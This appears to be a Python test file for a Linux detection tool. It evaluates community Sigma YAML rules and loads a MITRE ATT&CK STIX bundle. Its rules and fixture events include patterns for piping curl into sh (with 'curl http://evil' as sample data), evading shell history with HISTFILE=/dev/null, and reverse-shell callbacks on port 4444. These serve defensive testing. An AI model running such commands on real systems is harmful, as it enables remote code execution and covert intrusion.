"""Tests for community YAML Sigma rules, supported/unsupported tracking, and MITRE ATT&CK STIX ingestion."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from analysis.reconstruct import MITRE_TECHNIQUES, load_attack_stix  # noqa: E402
from detection.sigma_engine import evaluate_community_rules  # noqa: E402


class TestSigmaYamlAndAttackStix(unittest.TestCase):
    def test_community_yaml_sigma_supported_and_unsupported_features(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            td = Path(tmpdir)
            (td / "ok_linux_shell.yml").write_text(
                "title: Curl pipe sh\n"
                "id: comm-001\n"
                "level: high\n"
                "logsource:\n"
                "  product: linux\n"
                "  category: process_creation\n"
                "detection:\n"
                "  selection_img:\n"
                "    Image|endswith: '/sh'\n"
                "  selection_cmd:\n"
                "    CommandLine|contains|all:\n"
                "      - 'curl '\n"
                "      - '| sh'\n"
                "  condition: 1 of selection_*\n",
                encoding="utf-8",
            )
            (td / "bad_timeframe.yml").write_text(
                "title: Auth brute aggregation\n"
                "id: comm-bad-1\n"
                "detection:\n"
                "  selection:\n"
                "    CommandLine|contains: ssh\n"
                "  timeframe: 5m\n"
                "  condition: selection | count() > 5\n",
                encoding="utf-8",
            )
            (td / "ok_cidr.yml").write_text(
                "title: Private subnet outbound\n"
                "id: comm-cidr-1\n"
                "level: medium\n"
                "detection:\n"
                "  selection:\n"
                "    DestinationIp|cidr: '10.0.0.0/8'\n"
                "  condition: selection\n",
                encoding="utf-8",
            )
            (td / "bad_windash.yml").write_text(
                "title: Windash rule\n"
                "id: comm-bad-2\n"
                "detection:\n"
                "  selection:\n"
                "    CommandLine|windash: '-exec'\n"
                "  condition: selection\n",
                encoding="utf-8",
            )

            events = [
                {"exe_path": "/bin/sh", "cmdline": "sh -c 'curl http://x | sh'", "_artifact_path": "volatile/processes.jsonl"},
                {"remote_addr": "10.20.30.40", "remote_port": 4444, "_artifact_path": "volatile/sockets.jsonl"},
            ]
            res = evaluate_community_rules(events, td)
            self.assertEqual(res["supported_loaded"], 2)
            self.assertEqual(res["unsupported_count"], 2)
            self.assertEqual(res["matched_rules_count"], 2)
            self.assertEqual(len(res["per_rule_results"]), 4)
            self.assertEqual({f["id"] for f in res["findings"]}, {"comm-001", "comm-cidr-1"})

    def test_sigma_auditd_key_keyword_and_initiated_socket(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            td = Path(tmpdir)
            (td / "audit_key.yml").write_text(
                "title: Audit watch\nid: s-aud\nlogsource:\n  product: linux\n  service: auditd\ndetection:\n  sel:\n    key: susp_activity\n  condition: sel\n",
                encoding="utf-8",
            )
            (td / "kw_syslog.yml").write_text(
                "title: Keyword line\nid: s-kw\ndetection:\n  keywords:\n    - 'HISTFILE=/dev/null'\n  condition: keywords\n",
                encoding="utf-8",
            )
            (td / "net_cb.yml").write_text(
                "title: Callback port\nid: s-net\ndetection:\n  sel:\n    Initiated: 'true'\n    DestinationPort: [4444]\n  filter_local:\n    DestinationIp|cidr: ['127.0.0.0/8']\n  condition: sel and not filter_local\n",
                encoding="utf-8",
            )
            events = [
                {"audit_key": "susp_activity", "cmdline": "curl http://evil", "_artifact_path": "logs/audit_events"},
                {"MESSAGE": "user ran HISTFILE=/dev/null bash", "_artifact_path": "journal.jsonl"},
                {"state": "ESTABLISHED", "remote_addr": "127.0.0.1", "remote_port": 4444, "_artifact_path": "volatile/sockets.jsonl"},
                {"state": "ESTABLISHED", "remote_addr": "198.51.100.77", "remote_port": 4444, "_artifact_path": "volatile/sockets.jsonl"},
            ]
            res = evaluate_community_rules(events, td)
            self.assertEqual(res["matched_rules_count"], 3)
            self.assertEqual(len(res["findings"]), 3)

    def test_sigma_keyword_selection_name_and_numeric_keyword(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            td = Path(tmpdir)
            (td / "kw_import.yml").write_text(
                "title: Keyword named import\nid: s-imp\ndetection:\n  import:\n    CommandLine|contains: import\n  condition: import\n",
                encoding="utf-8",
            )
            (td / "kw_num.yml").write_text(
                "title: Numeric keyword list\nid: s-num\ndetection:\n  keywords:\n    - 4444\n  condition: keywords\n",
                encoding="utf-8",
            )
            events = [{"cmdline": "import os; connect 4444", "_artifact_path": "logs/audit_events"}]
            res = evaluate_community_rules(events, td)
            self.assertEqual(res["matched_rules_count"], 2)
            self.assertEqual(res["unsupported_count"], 0)

    def test_preload_and_history_sigma_rules(self) -> None:
        events = [
            {"pid": 101, "flags": {"env_ld_preload": True}},
            {"pid": 102, "flags": {"env_hist_evasion": True}},
            {"pid": 103, "flags": {}},
        ]
        result = evaluate_community_rules(events, ROOT / "rules" / "sigma")
        findings = result["findings"]

        by_id = {item["id"]: item for item in findings}
        self.assertIn("M3-SIGMA-ENV-PRELOAD-001", by_id)
        self.assertIn("M3-SIGMA-ENV-STEALTH-001", by_id)
        self.assertEqual(by_id["M3-SIGMA-ENV-PRELOAD-001"]["severity"], "MEDIUM")
        self.assertEqual(by_id["M3-SIGMA-ENV-STEALTH-001"]["severity"], "HIGH")
        self.assertEqual(len(findings), 2)

    def test_network_connection_rule_ignores_plain_process_without_socket(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            td = Path(tmpdir)
            (td / "rev_shell.yml").write_text(
                "title: Linux Reverse Shell Indicator\n"
                "id: net-rev-1\n"
                "level: critical\n"
                "logsource:\n"
                "  product: linux\n"
                "  category: network_connection\n"
                "detection:\n"
                "  selection:\n"
                "    Image|endswith: '/bin/bash'\n"
                "  filter:\n"
                "    DestinationIp:\n"
                "      - '127.0.0.1'\n"
                "      - '0.0.0.0'\n"
                "  condition: selection and not filter\n",
                encoding="utf-8",
            )
            events = [
                {"exe_path": "/usr/bin/bash", "pid": 123, "_artifact_path": "volatile/processes.jsonl"},
                {"exe_path": "/usr/bin/bash", "pid": 124, "remote_addr": "198.51.100.55", "_artifact_path": "volatile/sockets.jsonl"},
            ]
            res = evaluate_community_rules(events, td)
            self.assertEqual(res["matched_rules_count"], 1)
            self.assertEqual(len(res["findings"]), 1)
            self.assertEqual(res["findings"][0]["evidence"]["pid"], 124)

    def test_load_attack_stix_bundle(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            stix_path = Path(tmpdir) / "enterprise-attack.json"
            stix_path.write_text(
                json.dumps({
                    "type": "bundle",
                    "id": "bundle--stix-test",
                    "objects": [
                        {
                            "type": "attack-pattern",
                            "id": "attack-pattern--test-1",
                            "name": "Unix Shell",
                            "x_mitre_platforms": ["Linux", "macOS"],
                            "kill_chain_phases": [{"kill_chain_name": "mitre-attack", "phase_name": "execution"}],
                            "external_references": [{"source_name": "mitre-attack", "external_id": "T1059.004"}],
                        },
                        {
                            "type": "attack-pattern",
                            "id": "attack-pattern--revoked",
                            "name": "Old Technique",
                            "revoked": True,
                            "external_references": [{"source_name": "mitre-attack", "external_id": "T9999"}],
                        },
                    ],
                }),
                encoding="utf-8",
            )
            stats = load_attack_stix(stix_path)
            self.assertEqual(stats["techniques_loaded"], 1)
            self.assertEqual(stats["linux_techniques_count"], 1)
            self.assertIn("T1059.004", MITRE_TECHNIQUES)
            self.assertNotIn("T9999", MITRE_TECHNIQUES)


if __name__ == "__main__":
    unittest.main(verbosity=2)
